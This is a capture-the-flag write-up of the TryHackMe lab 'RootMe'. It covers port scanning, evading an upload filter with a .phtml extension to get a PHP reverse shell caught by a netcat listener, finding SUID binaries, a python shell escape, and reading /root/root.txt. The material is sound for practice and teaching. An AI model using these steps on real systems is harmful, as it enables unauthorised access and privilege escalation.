# RootMe (TryHackMe)

File-upload filter bypass to a reverse shell, then a SUID Python binary to root.

| | |
|---|---|
| Room | [tryhackme.com/room/rrootme](https://tryhackme.com/room/rrootme) |
| Difficulty | Easy |
| Date | 2025-10-21 |
| Techniques | nmap, ffuf directory enumeration, upload filter bypass (`.phtml`), PHP reverse shell, SUID abuse via GTFOBins |

---

## Recon

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: HackIT - Home
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
```

Apache on port 80. The base URL just shows "Can you root me".

Enumerating with ffuf finds two directories: `/panel/` and `/uploads/`.

## Foothold

`/panel/` is an upload form, which is a way in for a reverse shell.

1. The first upload attempt fails: the form blocks `.php`.
2. The alternative extension `.phtml` gets through.
3. Start a listener with `nc -lnvp 9001`, open the file under `/uploads/`, and the shell connects.

`user.txt` is in `/var/www/user.txt`.

## Privilege escalation

Look for SUID binaries:

```bash
find / -perm -u=s -type f 2>/dev/null
```

`/usr/bin/python2.7` is SUID. GTFOBins shows how to get a shell from it:

```bash
python -c 'import os; os.system("/bin/sh")'
```

The same trick works as a file read, which gets the root flag:

```bash
python -c 'print(open("/root/root.txt").read())'
```

## What I learned

- An upload filter that blocks one extension is not a filter. Try the alternatives (`.phtml`).
- Check SUID binaries early, and check every hit against GTFOBins.

Flags are redacted so the room isn't spoiled.
